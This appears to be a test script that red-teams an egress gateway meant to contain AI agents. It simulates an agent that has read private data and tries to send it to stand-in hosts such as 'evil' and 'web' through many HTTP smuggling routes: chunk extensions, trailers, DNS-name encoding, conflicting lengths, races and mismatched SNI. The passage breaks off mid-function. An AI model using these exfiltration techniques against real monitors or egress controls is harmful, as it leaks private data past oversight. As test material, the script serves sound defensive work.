"""Zones, byte budget, tasks and connections of the gateway for Agent Substrate: half attacks, half honest work.

    python eval/zone_attacks.py --seed N [--cases 280] [--only I] [-v]

Even numbers are attacks, odd ones honest work. A server of ours stands behind the gateway for every host and keeps every byte; what it received is
what counts. Each attack also runs with the protection off and counts only if it arrives there. No Docker is needed, no name is resolved, and nothing
leaves this computer: the name server is ours too.

Written on 24 December 2026 from the documentation alone, by somebody who had not seen the gateway's code or its fixes. No attack got through. It found
that a connection which the agent had closed counted as open for five more seconds. Since then it is a regression test, with one expectation changed:
the goodbye of a TLS connection (24 bytes) is part of what an upload costs. The gateway always counted it, but only after those five seconds.
On 25 December attack_names_of_nobody and honest_at_once were added, for two faults that a review of the code had found, and with them a name server.
attack_everything_at_once came after the first fix of these: a test of the counters alone had not seen that they counted the wrong thing.
"""
from __future__ import annotations

import argparse, asyncio, base64, collections, contextlib, dataclasses, gzip, hashlib, ipaddress, json, os, pathlib, random, socket, ssl, sys, tempfile, time, traceback
from concurrent.futures import ProcessPoolExecutor

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
_resolve = socket.getaddrinfo


def _loopback_only(host, *a, **k):
    if host not in ("127.0.0.1", "::1", "localhost", None, b"127.0.0.1"):
        raise socket.gaierror(f"no lookups outside, asked for {host!r}")
    return _resolve(host, *a, **k)


from cryptography.hazmat.primitives import serialization  # noqa: E402
from cryptography.x509.oid import ExtendedKeyUsageOID  # noqa: E402

from agentflick.relay.config import AgentIdentity, AuthConfig, load_config, parse_zones  # noqa: E402
from agentflick.relay.events import EventLog  # noqa: E402
from agentflick.relay.proxy import Relay  # noqa: E402
from agentflick.substrate.mitm import Mitm, MitmCA  # noqa: E402
from agentflick.substrate.pep import ActorStatus, StaticDirectory, SubstratePEP, server_context  # noqa: E402
from agentflick.substrate.tests.simulator import CA, Pki, _pem, atunnel  # noqa: E402
from agentflick.substrate.tests.test_mitm import SECRET, Creds, pool_json  # noqa: E402

NS = "team"
TASK, LIFE, OPENINGS, PER_CONN, SOURCE, DEST = 4096, 65536, 16384, 64, 262144, 262144   # docs/architecture.md, config.yaml
ZONES = {"crm": "sensitive_source", "store": "shared_store", "web": "untrusted_content", "saas": "allowed", "mail": "allowed", "tracker": "shared_saas",
         "llm": "trusted", "erp": "sensitive_write", "trap": "canary", "evil": None, "evil2": None}         # evil: on no list
FORBIDDEN = ["evil", "web", "erp"]
Got = collections.namedtuple("Got", "method target headers body")


def blob(n: int, key: str = "x") -> bytes:
    """n bytes that do not compress and that both ends can compute."""
    out = hashlib.shake_128(f"{key}/{n}".encode()).digest(n)
    return out


# --- the servers behind the gateway -------------------------------------------------------------------------------------------------------


class Goodbye(Exception):
    pass


class Rec:
    def __init__(self) -> None:
        self.host, self.sni, self.raw, self.plain, self.reqs, self.done = "?", None, 0, bytearray(), [], False


class Origin:
    """One listener for every host. Counts the raw bytes and keeps the decrypted ones. The path says how it answers."""

    def __init__(self, root: pathlib.Path) -> None:
        self.ca, self.root, self.ctxs, self.recs, self.dialed, self.names, self.at = CA("origin-ca"), root, {}, [], {}, [], {}
        self.ca_file = _pem(root / "origin-ca.pem", self.ca.cert)
        self.ctx = self.make("default.test")
        self.ctx.sni_callback = lambda sock, name, _: self.sni(sock, name)

    def make(self, name: str) -> ssl.SSLContext:
        cert, key = self.ca.issue("origin", server_name=name, eku=ExtendedKeyUsageOID.SERVER_AUTH)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(_pem(self.root / "o.pem", cert), _pem(self.root / "o.key", key))
        return ctx

    def sni(self, sock, name) -> None:
        if name:
            if name not in self.ctxs:
                self.ctxs[name] = self.make(name)
            sock.context = self.ctxs[name]
            self.last_sni = name

    async def start(self) -> None:
        self.server = await asyncio.start_server(self.handle, "127.0.0.1", 0, limit=1 << 20)
        self.port = self.server.sockets[0].getsockname()[1]

    async def lookup(self, host: str, port: int) -> list[str]:
        """The name server: an address for each name, and none for those that begin with `gone`. What somebody asks for has left all the same."""
        if host.startswith("gone"):
            self.names.append(host)
            raise OSError("no such name")
        if host not in self.at:
            self.at[host] = str(ipaddress.ip_address("93.0.0.1") + len(self.at))   # one of its own for each name
            self.at[self.at[host]] = host
        return [self.at[host]]

    async def open(self, address: str, port: int):
        """What the gateway calls to reach a host: the name is what a DNS server was asked for."""
        host = self.at[address]
        self.names.append(host.lower().rstrip("."))
        s = socket.socket()
        s.setblocking(False)
        s.bind(("127.0.0.1", 0))
        self.dialed[s.getsockname()[1]] = host.lower().rstrip(".")
        await asyncio.get_running_loop().sock_connect(s, ("127.0.0.1", self.port))
        return await asyncio.open_connection(sock=s)

    async def handle(self, r, w) -> None:
        rec = Rec()
        rec.host = self.dialed.get(w.get_extra_info("peername")[1], "?")
        self.recs.append(rec)
        inb, outb = ssl.MemoryBIO(), ssl.MemoryBIO()
        obj, buf = self.ctx.wrap_bio(inb, outb, server_side=True), bytearray()

        async def flush():
            if data := outb.read():
                w.write(data)
                await w.drain()

        async def fill():
            await flush()
            data = await r.read(1 << 16)
            if not data:
                raise EOFError
            rec.raw += len(data)
            inb.write(data)

        async def more():
            while True:
                try:
                    data = obj.read(1 << 16)
                    if not data:
                        raise Goodbye
                    break
                except ssl.SSLZeroReturnError:
                    raise Goodbye from None
                except ssl.SSLWantReadError:
                    await fill()
            rec.plain.extend(data)
            buf.extend(data)

        async def until(sep: bytes) -> bytes:
            while sep not in buf:
                await more()
            i = buf.index(sep) + len(sep)
            out = bytes(buf[:i])
            del buf[:i]
            return out

        async def exactly(n: int) -> bytes:
            while len(buf) < n:
                await more()
            out = bytes(buf[:n])
            del buf[:n]
            return out

        async def send(data: bytes):
            for i in range(0, len(data), 1 << 16):
                obj.write(data[i:i + (1 << 16)])
                await flush()

        try:
            while True:
                try:
                    obj.do_handshake()
                    break
                except ssl.SSLWantReadError:
                    await fill()
            rec.sni = getattr(self, "last_sni", None)
            await flush()
            while True:
                head = await until(b"\r\n\r\n")
                lines = head[:-4].split(b"\r\n")
                method, target = (lines[0].decode("latin-1").split(" ") + ["", ""])[:2]
                headers = [(k.strip().lower().decode("latin-1"), v.strip().decode("latin-1")) for k, _, v in (x.partition(b":") for x in lines[1:])]
                got, body = dict(headers), b""
                if got.get("expect", "").lower() == "100-continue":
                    await send(b"HTTP/1.1 100 Continue\r\n\r\n")
                if "transfer-encoding" in got:
                    while size := int((await until(b"\r\n")).split(b";")[0], 16):
                        body += (await exactly(size + 2))[:-2]
                    while (await until(b"\r\n")) != b"\r\n":
                        pass
                elif "content-length" in got:
                    body = await exactly(int(got["content-length"]))
                rec.reqs.append(Got(method, target, headers, body))
                if await self.answer(method, target, send) or "close" in got.get("connection", "").lower():   # RFC 9112, 9.6: the server has to
                    break
            with contextlib.suppress(ssl.SSLError):
                obj.unwrap()
            await flush()
        except Goodbye:                                                            # answers a TLS goodbye with its own, as servers do
            with contextlib.suppress(Exception):
                obj.unwrap()
            with contextlib.suppress(Exception):
                await flush()
        except (EOFError, ConnectionError, OSError, ssl.SSLError, ValueError):
            with contextlib.suppress(Exception):
                await flush()
                while data := await r.read(1 << 16):                              # whoever runs this server reads these bytes, too
                    rec.raw += len(data)
        finally:
            rec.done = True
            w.close()

    async def answer(self, method: str, target: str, send) -> bool:
        what, _, arg = target.split("?")[0].strip("/").rpartition("/")[2].partition("-")
        n = int(arg) if arg.isdigit() else 20
        ok = b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nX-Origin: 1\r\n"
        if what == "none":
            await send(b"HTTP/1.1 204 No Content\r\nX-Origin: 1\r\n\r\n")
        elif what == "same":
            await send(b'HTTP/1.1 304 Not Modified\r\nETag: "abc"\r\nX-Origin: 1\r\nContent-Length: 1234\r\n\r\n')
        elif what == "poll":                                                      # long polling: n milliseconds
            await asyncio.sleep(n / 1000)
            await send(ok + b"Content-Length: 20\r\n\r\n" + blob(20))
        elif what == "stream":                                                    # chunked, in five parts with pauses
            await send(ok + b"Transfer-Encoding: chunked\r\n\r\n")
            data = blob(n)
            step = max(1, n // 5)
            for i in range(0, n, step):
                await send(b"%x\r\n" % len(data[i:i + step]) + data[i:i + step] + b"\r\n")
                await asyncio.sleep(0.03)
            await send(b"0\r\n\r\n")
        elif what == "end":                                                       # no length: ends with the connection
            await send(ok + b"Connection: close\r\n\r\n" + blob(n))
            return True
        elif what == "hold":
            await asyncio.sleep(3)
            return True
        elif what == "moved":
            await send(b"HTTP/1.1 302 Found\r\nLocation: /big-20\r\nX-Origin: 1\r\nContent-Length: 0\r\n\r\n")
        else:                                                                     # big-N
            await send(ok + b"Content-Length: %d\r\n\r\n" % n + (b"" if method == "HEAD" else blob(n)))
        return False


# --- the gateway --------------------------------------------------------------------------------------------------------------------------


class World:
    def __init__(self, root: pathlib.Path, mode: str) -> None:
        root.mkdir()
        self.root, self.mode, self.pki, self.mitm_ca, self.boots = root, mode, Pki(root), CA("egress-mitm-ca"), 0
        self.origin, self.actors, self.zones, self.agents, self.names = Origin(root), {}, {}, {}, {}
        self.pool = pool_json(self.pki, self.mitm_ca)
        pem = self.mitm_ca.cert.public_bytes(serialization.Encoding.PEM).decode() + pathlib.Path(self.origin.ca_file).read_text()
        self.client = ssl.create_default_context(cadata=pem)
        # The sizes below were chosen for an opening of 517 bytes. With the post-quantum key of OpenSSL 3.5 it has 1.5 KB, and the one page that is
        # read after private data pays for it (docs/architecture.md): 8 of 280 honest jobs then sent more than the rest of the 4 KB.
        self.client.set_ecdh_curve("X25519")
        self.pem = pem

    async def start(self):
        await self.origin.start()
        self.relays = []
        await self.boot()
        return self

    async def boot(self) -> None:
        """Starts both front ends; a second time: a restart of the gateway."""
        for s in getattr(self, "servers", []):
            s.close()
        for old in self.relays:
            for t in list(old.tunnels):
                with contextlib.suppress(Exception):
                    t.close()
        self.boots += 1
        cfg = dataclasses.replace(load_config(), mode="strict", sessions_state=None)
        auth = AuthConfig("reject", self.agents, self.names)
        core = dataclasses.replace(cfg, auth=auth, sessions_state=str(self.root / "sessions.json"))
        zones = parse_zones(self.zone_file())
        log = lambda n: EventLog(self.root / f"{n}-{self.boots}.jsonl")  # noqa: E731
        self.pep_relay = Relay(cfg, zones, log("pep"), open_upstream=self.origin.open, resolve=self.origin.lookup)
        self.core_relay = Relay(core, zones, log("core"), open_upstream=self.origin.open, resolve=self.origin.lookup)
        self.relays = [self.pep_relay, self.core_relay]
        up = ssl.create_default_context(cafile=self.origin.ca_file)
        mitm = Mitm(MitmCA(self.pool, str(self.root / f"mitm{self.boots}")), up, Creds(), lambda addr: False)
        pep = SubstratePEP(self.pep_relay, StaticDirectory(self.actors), mitm)
        ctx = server_context(self.pki.server_cert, self.pki.server_key, self.pki.actor_ca_file)
        s1 = await asyncio.start_server(pep.handle, "127.0.0.1", 0, ssl=ctx)
        s2 = await asyncio.start_server(self.core_relay.handle_client, "127.0.0.1", 0)
        self.servers = [s1, s2]
        self.pep_relay.mode = self.core_relay.mode = self.mode
        self.pep_port, self.core_port = (s.sockets[0].getsockname()[1] for s in (s1, s2))

    def zone_file(self) -> dict:
        out: dict = {"default": "external_sink"}
        for h, z in self.zones.items():
            out.setdefault(z, []).append(h)
        return out

    def stop(self) -> None:
        for s in [*self.servers, self.origin.server]:
            s.close()


class Refused(Exception):
    pass


class Agent:
    def __init__(self, job: "Job", name: str) -> None:
        self.job, self.name = job, name
        self.cert = job.w.pki.atunnel_cert(NS, name, f"uid-{name}")

    @property
    def session(self) -> str:
        return self.name if self.job.front == "core" else f"{NS}/{self.name}"

    async def tunnel(self, host: str, proxied: bool = False, port: int = 443):
        """A way to the host up to the agent's own TLS: atunnel's CONNECT with an address, `https_proxy` in the actor, or the Docker relay."""
        w = self.job.w
        if self.job.front == "core":
            r, wr = await asyncio.open_connection("127.0.0.1", w.core_port, limit=1 << 20)
            key = base64.b64encode(f"{self.name}:key-{self.name}".encode())
            wr.write(b"CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\nProxy-Authorization: Basic %s\r\n\r\n" % (host.encode(), port, host.encode(), port, key))
        else:
            r, wr, status = await atunnel(w.pki, w.pep_port, self.cert, "192.0.2.1:3128" if proxied else f"203.0.113.7:{port}")
            if b" 200" not in status.split(b"\r\n")[0]:
                raise Refused(status)
            if not proxied:
                return r, wr
            wr.write(b"CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n" % (host.encode(), port, host.encode(), port))
        status = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 5)
        if b" 200" not in status.split(b"\r\n")[0]:
            raise Refused(status + await asyncio.wait_for(r.read(4000), 5))
        return r, wr

    async def connect(self, host: str, *, sni: str | None = None, ctx: ssl.SSLContext | None = None, proxied: bool | None = None) -> "Conn":
        r, w = await self.tunnel(host, self.job.proxied if proxied is None else proxied)
        try:
            await asyncio.wait_for(w.start_tls(ctx or self.job.w.client, server_hostname=sni or host), 5)
        except BaseException:
            w.close()
            raise
        c = Conn(self, host, r, w)
        self.job.conns.append(c)
        return c

    async def ask(self, host: str, raw: bytes, method: str = "GET", conn: "Conn | None" = None):
        c = conn or await self.connect(host)
        try:
            return await c.ask(raw, method)
        finally:
            if conn is None:
                c.close()

    async def get(self, host: str, path: str = "/big-20"):
        return await self.ask(host, req("GET", host, path))


Answer = collections.namedtuple("Answer", "status headers body interim")


class Conn:
    def __init__(self, agent, host, r, w) -> None:
        self.agent, self.host, self.r, self.w = agent, host, r, w

    async def ask(self, raw: bytes, method: str = "GET", timeout: float = 8) -> Answer:
        self.w.write(raw)
        await asyncio.wait_for(self.w.drain(), timeout)
        return await self.answer(method, timeout)

    async def answer(self, method: str = "GET", timeout: float = 8) -> Answer:
        interim = 0
        while True:
            head = await asyncio.wait_for(self.r.readuntil(b"\r\n\r\n"), timeout)
            status = int(head.split(b" ")[1])
            if status >= 200:
                break
            interim += 1
        h = {k.strip().lower().decode(): v.strip().decode("latin-1") for k, _, v in (x.partition(b":") for x in head[:-4].split(b"\r\n")[1:])}
        if method == "HEAD" or status in (204, 304):
            body = b""
        elif "chunked" in h.get("transfer-encoding", ""):
            body = b""
            while size := int(await asyncio.wait_for(self.r.readuntil(b"\r\n"), timeout), 16):
                body += (await asyncio.wait_for(self.r.readexactly(size + 2), timeout))[:-2]
            await self.r.readuntil(b"\r\n")
        elif "content-length" in h:
            body = await asyncio.wait_for(self.r.readexactly(int(h["content-length"])), timeout)
        else:
            body = await asyncio.wait_for(self.r.read(-1), timeout)
        return Answer(status, h, body, interim)

    def close(self) -> None:
        with contextlib.suppress(Exception):
            self.w.close()


def req(method: str, host: str, target: str, body: bytes | None = None, headers=(), length: bool = True) -> bytes:
    lines = [f"{method} {target} HTTP/1.1", f"Host: {host}"] + [f"{k}: {v}" for k, v in headers]
    if body is not None and length:
        lines.append(f"Content-Length: {len(body)}")
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + (body or b"" if length else b"")


def chunks(rnd, data: bytes, most: int = 4000, ext: str = "", trailer: str = "") -> bytes:
    out, i = b"", 0
    while i < len(data):
        n = rnd.randint(1, most)
        out += b"%x%s\r\n" % (len(data[i:i + n]), ext.encode()) + data[i:i + n] + b"\r\n"
        i += n
    return out + b"0\r\n" + trailer.encode() + b"\r\n"


LOST = (OSError, EOFError, asyncio.IncompleteReadError, asyncio.LimitOverrunError, asyncio.TimeoutError, ssl.SSLError, Refused, ValueError, IndexError)


class Job:
    """One case on one side: its own agents and its own hosts, so that no case spends the budget of another one."""

    def __init__(self, w: World, i: int, seed: int, front: str, proxied: bool) -> None:
        self.w, self.i, self.rnd, self.front, self.proxied = w, i, random.Random(f"{seed}/{i}/case"), front, proxied
        self.off, self.conns, self.marker, self.first, self.t0 = w.mode == "off", [], b"Q" + blob(9, f"{seed}/{i}").hex().encode(), {}, 0
        self.host = {k: f"{k}{i}.test" for k in ZONES}
        self.a, self.b = Agent(self, f"a{i}"), Agent(self, f"b{i}")
        self.note = f"{front}{'/proxy' if proxied else ''}"

    def __getattr__(self, name):                                                  # j.crm is the name of this case's CRM
        if name in ZONES:
            return self.host[name]
        raise AttributeError(name)

    @property
    def relay(self) -> Relay:
        return self.w.core_relay if self.front == "core" else self.w.pep_relay

    def rules(self) -> list:
        hosts = [x for h in self.host.values() for x in (h, f"*.{h}")]
        return [{"https": {"hostnames": hosts}}] if self.front == "https" else [{"tls_passthrough": {"hostnames": hosts, "ports": {"numbers": [443]}}}]

    # what the servers of this case received since `snap`
    def recs(self, *hosts: str) -> list[Rec]:
        return [r for r in self.w.origin.recs if any(r.host == h or r.host.endswith("." + h) for h in hosts)]

    def snap(self) -> None:
        self.first = {id(r): (len(r.plain), r.raw) for r in self.w.origin.recs}
        self.names0 = len(self.w.origin.names)

    def plain(self, *hosts: str) -> int:
        return sum(len(r.plain) - self.first.get(id(r), (0, 0))[0] for r in self.recs(*hosts))

    def raw(self, *hosts: str) -> int:
        return sum(r.raw - self.first.get(id(r), (0, 0))[1] for r in self.recs(*hosts))

    def new(self, *hosts: str) -> int:
        return sum(id(r) not in self.first for r in self.recs(*hosts))

    def asked(self, *hosts: str) -> list[str]:
        return [n for n in self.w.origin.names[self.names0:] if any(n == h or n.endswith("." + h) for h in hosts)]

    def reqs(self, host: str) -> list[Got]:
        return [q for r in self.recs(host) for q in r.reqs]

    def forget(self, host: str) -> None:
        self.w.origin.recs[:] = [r for r in self.w.origin.recs if r.host != host]

    async def settle(self, t: float = 0.08) -> None:
        last = None
        while (now := sum(r.raw for r in self.w.origin.recs)) != last:
            last = now
            await asyncio.sleep(t)

    def end_task(self, agent: Agent, clean: bool) -> None:
        if not self.off:
            self.relay.end_task(agent.session, clean)

    async def make_guarded(self, agent: Agent | None = None, order: str | None = None, big: bool = True) -> None:
        """Reads a page from outside and private data the way an agent does. The marker counts as known only after this."""
        agent = agent or self.a
        n = self.rnd.choice([60000, 100000]) if big else 300                      # far from the size of what is sent: the sensor is another matter
        steps = [(self.crm, f"/big-{n}"), (self.rnd.choice([self.web, self.tracker]), "/big-3000")]
        if order is None:
            order = self.rnd.choice(["crm first", "page first", "store"])
        if order == "page first":
            steps.reverse()
        elif order == "store":
            steps = [(self.store, f"/big-{n}")]
        for host, path in steps:
            a = await agent.get(host, path)
            assert a.status == 200, (host, a)
        self.note += f", guarded by {order}"


async def quietly(coro):
    try:
        return await coro
    except LOST as e:
        return e


# --- attacks: each returns what arrived that should not have, or None ---------------------------------------------------------------------


def judge(j: Job, hosts: list[str], limit: int | None = 0) -> str | None:
    """limit 0: hosts to which a guarded session may send nothing at all. Otherwise the budget of one task for all these hosts together."""
    plain, names = j.plain(*hosts), j.asked(*hosts)
    if limit == 0:
        if plain:
            return f"{plain} bytes arrived at {hosts}"
        if j.new(*hosts) or names:
            return f"a connection was opened to {names or hosts}"
        return None
    cost = plain + sum(map(len, names)) + PER_CONN * len(names)
    j.note += f" (counted {cost})"
    return f"{plain} bytes and {len(names)} names arrived, {cost} together, the budget is {limit}" if cost > limit else None


def pay(j: Job, host: str, n: int) -> bytes:
    return (j.marker + b"." + base64.b64encode(blob(n)))[:max(n, len(j.marker))]


async def burst(j: Job, agent: Agent, host: str, how: str, n: int, conn: Conn | None = None) -> None:
    """Sends n bytes, the marker first, in one of many ways. Goes on after a refusal, as a fooled agent would."""
    rnd, data = j.rnd, pay(j, host, n)

    async def one(raws: list[bytes], c: Conn | None = conn, wait: bool = True, pause: float = 0.0) -> None:
        mine = c
        try:
            mine = mine or await agent.connect(host)
            for raw in raws:
                mine.w.write(raw)
                await asyncio.wait_for(mine.w.drain(), 3)
                if pause:
                    await asyncio.sleep(pause)
                if wait:
                    await mine.answer(timeout=1.5)
            while not wait:                                                        # until no more answers come
                await mine.answer(timeout=0.3)
        except LOST:
            pass
        finally:
            if c is None and mine is not None:
                mine.close()

    if how == "body":
        await one([req("POST", host, "/up", data)])
    elif how == "chunked":
        await one([req("POST", host, "/up", b"", [("Transfer-Encoding", "chunked")], length=False) + chunks(rnd, data, rnd.choice([10, 300, 5000]))])
    elif how == "chunk extensions":
        parts = [data[k:k + 200].decode() for k in range(0, n, 200)]
        await one([req("POST", host, "/up", b"", [("Transfer-Encoding", "chunked")], length=False) + b"".join(b"1;x=%s\r\na\r\n" % p.encode() for p in parts) + b"0\r\n\r\n"])
    elif how == "trailers":
        await one([req("POST", host, "/up", b"", [("Transfer-Encoding", "chunked")], length=False) + b"1\r\na\r\n0\r\n" + b"".join(
            b"X-%d: %s\r\n" % (k, data[k:k + 500]) for k in range(0, n, 500)) + b"\r\n"])
    elif how == "headers":
        for k in range(0, n, 6000):
            await one([req("GET", host, "/big-20", None, [(f"X-D{m}", data[k + m:k + m + 1000].decode()) for m in range(0, min(6000, n - k), 1000)])])
    elif how == "addresses":
        await one([req("GET", host, f"/big-20?q={data[k:k + 700].hex()}") for k in range(0, n, 700)])
    elif how == "names":
        text = data.hex()
        for k in range(0, min(len(text), 2400), 60):
            await quietly(agent.get(f"{text[k:k + 60]}.{host}"))
    elif how == "many requests":
        step = rnd.choice([40, 200, 900])
        await one([req("POST", host, "/up", data[k:k + step]) for k in range(0, n, step)][:150])
    elif how == "pipelined":
        step = rnd.choice([100, 700, 1500])
        await one([b"".join(req("POST", host, "/up", data[k:k + step]) for k in range(0, n, step))], wait=False)
    elif how == "connections in turn":
        step = max(200, n // 40)
        for k in range(0, n, step):
            await one([req("POST", host, "/up", data[k:k + step])], None)
    elif how == "connections at once":
        many, step = rnd.choice([4, 12, 30]), 0
        step = max(100, n // many)
        ready = [await quietly(agent.connect(host)) for _ in range(many)]
        await asyncio.gather(*(one([req("POST", host, "/up", data[k * step:(k + 1) * step])], c) for k, c in enumerate(ready) if isinstance(c, Conn)))
    elif how == "tiny pieces":
        raw = req("POST", host, "/up", data)
        size = max(1, len(raw) // 500)
        await one([raw[k:k + size] for k in range(0, len(raw), size)], wait=False)
    elif how == "slowly":
        raw = req("POST", host, "/up", data)
        size = len(raw) // 12 + 1
        await one([raw[k:k + size] for k in range(0, len(raw), size)], wait=False, pause=0.04)
    elif how == "length too small":
        await one([req("POST", host, "/up", None, [("Content-Length", str(rnd.choice([0, 1, 20])))]) + data], wait=False)
    elif how == "length too big":
        await one([req("POST", host, "/up", None, [("Content-Length", str(n * 3))]) + data], wait=False)
    elif how == "two lengths":
        await one([req("POST", host, "/up", None, [("Content-Length", "1"), ("Content-Length", str(n))]) + data], wait=False)
    elif how == "odd length":
        await one([req("POST", host, "/up", None, [("Content-Length", rnd.choice([f"+{n}", f"-{n}", f"0x{n:x}", f"1_0", f"{n}, {n}", "", f" 0{n}"]))]) + data], wait=False)
    elif how == "length and chunked":
        await one([req("POST", host, "/up", None, [("Content-Length", "5"), ("Transfer-Encoding", rnd.choice(["chunked", "Chunked", "x, chunked"]))]) + chunks(rnd, data)], wait=False)
    elif how == "compressed":
        await one([req("POST", host, "/up", gzip.compress(j.marker + blob(n)), [("Content-Encoding", "gzip")])])
    elif how == "bare text":
        await one([data], wait=False)
    elif how == "expect":
        await one([req("POST", host, "/up", None, [("Content-Length", str(n)), ("Expect", "100-continue")]) + data], wait=False)
    elif how == "upgrade":
        await one([req("GET", host, "/big-20", None, [("Connection", "Upgrade"), ("Upgrade", "websocket"), ("Sec-WebSocket-Key", "eHh4eHh4eHh4eHh4eHh4eA==")]) + data], wait=False)
    elif how == "no goodbye":                                                      # leaves after sending, without reading anything
        for k in range(0, n, 1500):
            c = await quietly(agent.connect(host))
            if isinstance(c, Conn):
                c.w.write(req("POST", host, "/up", data[k:k + 1500]))
                with contextlib.suppress(*LOST):
                    await asyncio.wait_for(c.w.drain(), 2)
                c.close()
    else:
        raise AssertionError(how)


WAYS = ["body", "chunked", "chunk extensions", "trailers", "headers", "addresses", "names", "many requests", "pipelined", "connections in turn",
        "connections at once", "tiny pieces", "slowly", "length too small", "length too big", "two lengths", "odd length", "length and chunked", "compressed",
        "bare text", "expect", "upgrade", "no goodbye"]


async def attack_forbidden(j: Job):
    """A guarded session sends to a host that may get nothing."""
    where, how = j.rnd.choice(FORBIDDEN), j.rnd.choice(WAYS)
    j.note += f" -> {where}, {how}"
    await j.make_guarded()
    await j.settle(0.03)
    j.snap()
    await burst(j, j.a, j.host[where], how, j.rnd.choice([30, 300, 3000, 20000]))
    await j.settle()
    return judge(j, [j.host[where]])


async def attack_budget(j: Job):
    """A guarded session sends more than its budget to approved hosts, in one or more ways, one after the other."""
    hosts = [j.host[h] for h in j.rnd.sample(["saas", "mail", "tracker"], j.rnd.randint(1, 3))]
    hows = [j.rnd.choice(WAYS) for _ in range(j.rnd.randint(1, 3))]
    j.note += f" -> {hosts}, {hows}"
    await j.make_guarded()
    await j.settle(0.03)
    j.snap()
    for how in hows:
        await burst(j, j.a, j.rnd.choice(hosts), how, j.rnd.choice([900, 3500, 5000, 9000, 40000]))
    await j.settle()
    return judge(j, hosts, TASK)


async def attack_together(j: Job):
    """The same with all ways at the same time."""
    hosts = [j.saas, j.mail]
    hows = [j.rnd.choice([x for x in WAYS if x != "names"]) for _ in range(5)]
    j.note += f" -> {hows} at once"
    await j.make_guarded()
    j.snap()
    await asyncio.gather(*(burst(j, j.a, hosts[k % 2], how, 3500) for k, how in enumerate(hows)))
    await j.settle()
    return judge(j, hosts, TASK)


async def attack_open_before(j: Job):
    """A connection is opened (and used) before the session is guarded; the marker goes out on it right after."""
    where = j.rnd.choice(["evil", "web", "saas", "tracker"])
    state = j.rnd.choice(["idle", "used", "half a head", "half a body", "chunked body"])
    many = j.rnd.choice([1, 1, 3, 20])
    host, n = j.host[where], j.rnd.choice([300, 5000, 30000])
    if where in ("saas", "tracker"):
        n = max(n, 5000)
    j.note += f" -> {many} x {where} opened before, {state}, {n} bytes"
    await j.a.get(j.web, "/big-3000")
    conns = [await j.a.connect(host) for _ in range(many)]
    for c in conns:
        if state == "used":
            await c.ask(req("GET", host, "/big-900"))
        elif state == "half a head":
            c.w.write(b"POST /up HTTP/1.1\r\nHost: %s\r\nX-A: b" % host.encode())
        elif state == "half a body":
            c.w.write(req("POST", host, "/up", None, [("Content-Length", str(100000))]) + b"a" * 2000)
        elif state == "chunked body":
            c.w.write(req("POST", host, "/up", None, [("Transfer-Encoding", "chunked")]) + b"5\r\nhello\r\n")
    await asyncio.sleep(0.05)
    await j.settle(0.05)
    crm = await j.a.connect(j.crm)
    j.snap()
    crm.w.write(req("GET", j.crm, "/big-60000"))
    await asyncio.wait_for(crm.r.readexactly(200), 5)                              # it knows something private from here on
    data = pay(j, host, n)
    raw = {"idle": req("POST", host, "/up", data), "used": req("POST", host, "/up", data), "half a head": b"\r\nX-M: " + data[:8000] + b"\r\n\r\n",
           "half a body": data, "chunked body": chunks(j.rnd, data)}[state]

    async def one(c):
        size = j.rnd.choice([len(raw), 500])
        with contextlib.suppress(*LOST):
            for k in range(0, len(raw), size):
                c.w.write(raw[k:k + size])
                await asyncio.wait_for(c.w.drain(), 2)
    await asyncio.gather(*map(one, conns))
    await j.settle()
    if where in ("saas", "tracker"):
        return judge(j, [host], TASK)
    got = j.plain(host)
    return f"{got} bytes arrived at {host} on a connection opened before" if got else None


async def attack_race(j: Job):
    """Reads the private data and opens the way out at the same moment, many times; sends only what it knows."""
    host, many = j.evil, j.rnd.choice([1, 4, 10])
    j.note += f" -> crm and {many} x evil at the same moment"
    await j.a.get(j.web, "/big-3000")
    j.snap()
    knows = asyncio.Event()

    async def read():
        await asyncio.sleep(j.rnd.choice([0, 0.002, 0.01]))
        a = await quietly(j.a.get(j.crm, "/big-50000"))
        assert isinstance(a, Answer), a
        knows.set()

    async def out(k):
        c = await quietly(j.a.connect(host))
        await knows.wait()
        if isinstance(c, Conn):
            with contextlib.suppress(*LOST):
                c.w.write(req("POST", host, "/up", pay(j, host, 400)))
                await c.w.drain()
                await c.answer(timeout=0.5)
    await asyncio.gather(read(), *map(out, range(many)))
    await j.settle()
    got = j.plain(host)
    return f"{got} bytes arrived at {host}" if got else None


async def attack_clean_fetch(j: Job):
    """Private data only, nothing from outside: one page may be asked for, with up to 4 KB; an unlisted host stays closed."""
    kind = j.rnd.choice(["too much", "second page", "two at once", "unlisted", "keep-alive"])
    j.note += f" -> clean first fetch, {kind}"
    await j.a.get(j.crm, "/big-60000")
    j.snap()
    if kind == "unlisted":
        await burst(j, j.a, j.evil, j.rnd.choice(WAYS), 500)
        await j.settle()
        return judge(j, [j.evil])
    if kind == "too much":
        await burst(j, j.a, j.web, j.rnd.choice([x for x in WAYS if x != "names"]), j.rnd.choice([5000, 20000]))
    elif kind == "keep-alive":
        c = await j.a.connect(j.web)
        for _ in range(12):
            if isinstance(await quietly(c.ask(req("POST", j.web, "/up", pay(j, j.web, 500)), timeout=1.5)), BaseException):
                break
    elif kind == "two at once":
        await asyncio.gather(*(burst(j, j.a, j.web, "body", 2500) for _ in range(6)))
    else:
        await j.a.get(j.web, "/big-3000")
        await j.settle(0.03)
        j.snap()
        await burst(j, j.a, j.web, j.rnd.choice(WAYS), 500)
        await j.settle()
        return judge(j, [j.web])
    await j.settle()
    got, raw = j.plain(j.web), j.raw(j.web)
    if j.front != "https" and raw > TASK:                                          # "what that request may carry, TLS opening included"
        return f"{raw} raw bytes arrived with the clean first fetch"
    return f"{got} bytes arrived with the clean first fetch" if got > TASK else None


async def attack_names(j: Job):
    """Another name inside than outside."""
    kind = j.rnd.choice(["sni", "host", "case", "connect case", "sni of nobody"])
    if kind in ("sni", "sni of nobody") and j.front == "https":
        j.proxied = True
    elif kind == "sni":
        j.proxied = j.front != "core"
    j.note += f" -> other name, {kind}"
    await j.make_guarded()
    j.snap()
    free = ssl._create_unverified_context()
